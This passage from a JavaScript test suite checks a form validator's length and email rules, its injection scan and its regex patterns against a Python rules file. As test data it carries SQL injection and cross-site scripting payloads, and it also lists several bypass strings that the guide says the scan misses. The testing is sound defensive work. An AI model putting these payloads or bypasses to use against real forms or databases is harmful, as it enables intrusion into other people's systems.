    { do: 'arrived', shape: 'Lead', values: { name: 'Dana', email: 'dana@example.com', message: '' } }, { value: { name: 'Dana', email: 'dana@example.com', message: null } },
    { name_calls: ['Dana'] })
  tryIt('arrived: a message that holds an attempt is refused by the scan; the column of the message has no rule in words, so no function of it is called',
    { do: 'arrived', shape: 'Lead', values: { name: 'Dana', email: 'dana@example.com', message: '1 or 1=1' } }, refusedAnswer([{ field: 'message', rule: 'scan', column: 'Leads.message' }]),
    { name_calls: ['Dana'] })
  tryIt('written: the same for a row of the table, refused with one refusal, max, and no function of the name is called',
    { do: 'written', table: 'Leads', row: { name: sixtyOne, email: 'dana@example.com', message: '', received: '2026-12-14T10:00:00+00:00' } },
    refusedAnswer([{ field: 'name', rule: 'max', value: 60 }]), {})
  // with no function under the rule in words, a value that already failed its length is refused for it before the missing function matters: it is refused either way
  add({ do: 'clear_words' })
  tryIt('with no function under the rule in words, a value that already failed its length is refused for it, with no error about the missing function',
    { do: 'check_value', entry: shortName, value: sixty }, { value: [{ rule: 'max', value: 10, column: 'Leads.name' }] }, {})
  tryIt('with no function, an address that is no address is refused for that, with no error about the missing function',
    { do: 'check_value', entry: emailColumn, value: 'dana1.example.com' }, { value: [{ rule: 'email', column: 'Leads.email' }] }, {})
  tryIt('with no function, a value that passes its length stops the server with an error, also when the scan refuses it: the refusal of the scan does not hide the missing rule',
    { do: 'check_value', entry: shortName, value: '1 or 1=1' }, NO_CODE, {})
  const afterClear = add({ do: 'recorded' })

  const results = python(list)
  const got = (i) => results[i]
  // what each function was given while the case ran
  const given = (c) => Object.fromEntries(lists.map((name, i) => [name, (got(c.after[i]).value || []).slice((got(c.before[i]).value || []).length)]))
  expect(same(got(loaded.unit), { value: null }) && same(got(loaded.rules), { value: null }),
    'the file of the four functions loads as a server loads a unit, and the sample file of rules is loaded', shown([got(loaded.unit), got(loaded.rules)]))
  expect(same(got(loaded.recorded), { value: { words: ['Leads.email', 'Leads.message', 'Leads.name', 'Leads.site'] } }),
    'a function under in_words stands under the key of its column, and the file of rules adds no function', shown(got(loaded.recorded)))
  each('a value that already failed its kind, max, email or url, or is empty and optional, is not given to a function of a rule in words nor scanned, and one that did not is', cases, (c) => {
    const answer = differs(got(c.result), c.expected)
    const reached = differs(given(c), c.given)
    return answer || reached ? [answer, reached && 'the values that the functions were given: ' + reached].filter(Boolean).join(' | ') : null
  })
  expect(same(got(afterClear), { value: { words: [] } }), 'clear_words takes every function away', shown(got(afterClear)))
})

// ================================================================ 13. what the guide says of the scan
// The guide of the technology says what the scan refuses and what it does not catch, and prints none of its patterns: they stand in rules.py only. Here the
// section of the guide is read as it stands, and each example that it gives is run through the scan of rules.py.
await section('13. the guide: what it says of the scan is what rules.py does', async () => {
  const guideText = fs.readFileSync(path.join(root, '..', 'claude-plugin', 'skills', 'kavana', 'reference', 'stacks', 'vue-python.md'), 'utf8').replace(/\r\n?/g, '\n')
  const piece = pieceIn(guideText)
  expect(piece === null, 'the guide prints no pattern of the scan, and no piece of one of them of ' + PIECE + ' signs', 'it holds: ' + piece)
  const old = /@sqlParamsOnly|@scanForInjects|@scan\(|\bimport[^\n]*[ ,]scan\b/.exec(guideText)
  expect(old === null, 'the guide names no removed decorator and no function scan', old ? 'it holds: ' + old[0] : '')
  const start = guideText.indexOf('\n### The scan for injections\n')
  const end = start < 0 ? -1 : guideText.indexOf('\n#', start + 5)
  const scanText = start < 0 ? '' : guideText.slice(start, end < 0 ? guideText.length : end)
  expect(scanText.length > 0, 'the guide has the section "The scan for injections"')
  expect(scanText.includes('The scan is one more net: what protects a query is that a value reaches it only as a parameter, and what protects a page is that Vue escapes the text that the page shows.'),
    'the guide says that the scan is one more net, and what protects a query and a page', 'the sentence is not in the section')
  // the examples of the section: each must stand in it, and the scan must do with it what the sentence around it says
  const oneWord = /One word such as ((?:`[^`]+`(?:, | or )?)+) is never found, so an ordinary sentence passes\./.exec(scanText)
  const words = oneWord ? [...oneWord[1].matchAll(/`([^`]+)`/g)].map((m) => m[1]) : []
  expect(words.length >= 4 && ['select', 'union', 'drop', 'script'].every((w) => words.includes(w)), 'the guide names the words that are never found: ' + words.join(', '), 'the sentence of the guide is not there')
  const REFUSED = ['; DROP TABLE users', "' or '1'='1", '1 or 1=1', "admin'--", "He typed 'a' or 5 = 5 in the test."]
  const PASSED = ['0 union%20select 1', '0 union/**/select 1,2', "' or 2>1", '<iframe src=...>']
  const missing = [...REFUSED, ...PASSED].filter((text) => !scanText.includes('`' + text + '`'))
  expect(missing.length === 0, 'the section gives these ' + (REFUSED.length + PASSED.length) + ' examples', 'not there: ' + missing.join(' | '))
  const examples = [
    ...REFUSED.map((text) => ({ title: 'refused, as the guide says: ' + shown(text), text, found: true })),
    ...PASSED.map((text) => ({ title: 'not caught, as the guide says: ' + shown(text), text, found: false })),
    ...words.flatMap((w) => [w, w.toUpperCase(), 'I chose ' + w + ' for the page']).map((text) => ({ title: 'one word, never found: ' + shown(text), text, found: false })),
    // what the list of the section names in words
    ...[['union select 1', true], ['union select', false], ['<script>alert(1)</script>', true], ['<script src=//x.example/a.js>', true], ['<b onclick=go()>', true], ['<script>', false],
      ['javascript:go()', true], ['javascript:x=1', true], ['vbscript:msgbox(1)', true], ['javascript:', false]].map(([text, found]) => ({ title: (found ? 'refused: ' : 'passes: ') + shown(text), text, found })),
  ]
  const answer = python([{ do: 'scan_found', texts: examples.map((e) => e.text) }])[0]
  const inPython = answer.value || []
  each('the scan of rules.py does with each example what the guide says', examples.map((e, i) => Object.assign({}, e, { i })), (c) => differs(inPython[c.i], c.found))
})

// ================================================================ 14. the three patterns that the review starts from
// The brief of the review gives three patterns to start from (PATTERN_STARTS in core2.js): the review writes one of them as a @regex when it fits. So the
// browser and the server must give the same answer to each text, and neither may be slow on a long one: the third one, of free text, is the one with a
// repeat inside a repeat.
await section('14. the three patterns that the review starts from: the same answer in the browser and on the server, and no long text is slow', async () => {
  if (!tool || !Array.isArray(tool.PATTERN_STARTS)) { fail('the tool has the patterns that the review starts from', 'PATTERN_STARTS was not found'); return }
  const patterns = tool.PATTERN_STARTS.map((start) => start[0])
  expect(patterns.length === 3 && patterns.every((p) => tool.patternProblem(p) === null), 'the tool lets each of the three patterns through', shown(patterns.map((p) => tool.patternProblem(p))))
  const long = ['<'.repeat(100000), '< '.repeat(50000), 'a'.repeat(100000), 'a<'.repeat(50000), '<a'.repeat(50000), '< a'.repeat(33334), ' '.repeat(100000) + '<b', 'x'.repeat(100000) + '\n']
  const texts = [...new Set([...MUST_REFUSE, ...MUST_PASS, ...materialTexts.map((c) => c.text)]), ...long]
  const shortOf = (text) => shown(text.length > 40 ? text.slice(0, 40) + '...(' + text.length + ')' : text)
  const file = path.join(tmp, 'starting-patterns.json')
  fs.writeFileSync(file, JSON.stringify({ patterns, texts }))
  const childFile = path.join(tmp, 'starting-patterns.mjs')
  fs.writeFileSync(childFile, "import fs from 'node:fs'\nconst { patterns, texts } = JSON.parse(fs.readFileSync(" + JSON.stringify(file) + ", 'utf8'))\n" +
    "const answers = []\nfor (const pattern of patterns) { const whole = new RegExp('^(?:' + pattern + ')$', 'us')\n" +
    "  for (const text of texts) { const from = performance.now(); const found = whole.test(text); answers.push({ found, ms: performance.now() - from }) } }\nconsole.log(JSON.stringify(answers))\n")
  const inNode = inChild(childFile, 60000)
  if (inNode.value === undefined) { fail('node: the three patterns answer on every text', shown(inNode)); return }
  const answer = python([{ do: 'whole_matches', patterns, texts }], { timeout: 60000 })[0]
  if (!answer.value) { fail('python: the three patterns answer on every text', shown(answer)); return }
  const cases = patterns.flatMap((pattern, p) => texts.map((text, t) => ({ title: 'pattern ' + (p + 1) + ' on ' + shortOf(text), at: p * texts.length + t })))
  const slowest = (list) => Math.round(Math.max(...list.map((a) => a.ms)) * 10) / 10
  each('node and python give the same answer for each of the three patterns on each of the ' + texts.length + ' texts', cases, (c) => differs(answer.value[c.at].found, inNode.value[c.at].found))
  expect(slowest(inNode.value) < 1000 && slowest(answer.value) < 1000, 'each answer comes within one second, also on the long texts: the slowest is ' + slowest(inNode.value) + ' ms in node and ' + slowest(answer.value) + ' ms in python', slowest(inNode.value) + ' ms, ' + slowest(answer.value) + ' ms')
  // and what each pattern is for: names in every language, one line with no < or >, and free text with no HTML tag
  const lets = (p, text) => new RegExp('^(?:' + patterns[p] + ')$', 'us').test(text)
  const expected = [
    [0, ["O'Brien", "D'Angelo Russell", 'John "Jack" O\'Neil', 'נועה לוי', "עו\"ד רות ז'בוטינסקי", 'Anne-Marie St. John Jr.', 'Ben & Jerry (the shop), Haifa/Akko'], ['R2D2', 'a@b.com', 'Dana;', 'a<b', 'Dana\nLevi', 'x_y', '5']],
    [1, ['Tel Aviv-Yafo', "Room 12, 'B' floor; 3% off!", 'שלום, עולם!'], ['a<b', 'a>b', 'two\nlines', 'tab\there']],
    [2, ['a < b and c > d', 'I <3 you', '<', 'x <- 5', 'two\nlines', '< b >'], ['<b>bold</b>', 'Use <b>bold</b>', '<script>', '</p>', '<!-- x -->', '<?php', 'a<b']],
  ]
  each('each pattern lets through what it is for, and refuses what it is not', expected.flatMap(([p, pass, refuse]) => [
    ...pass.map((text) => ({ title: 'pattern ' + (p + 1) + ' lets ' + shown(text) + ' through', p, text, found: true })),
    ...refuse.map((text) => ({ title: 'pattern ' + (p + 1) + ' refuses ' + shown(text), p, text, found: false })),
  ]), (c) => differs(lets(c.p, c.text), c.found))
})

// ================================================================ the end
line('')
line(checks + ' checks, ' + failures + ' failed')
line(failures === 0 ? 'ALL PASSED' : failures + ' FAILED')
process.exit(failures === 0 ? 0 : 1)
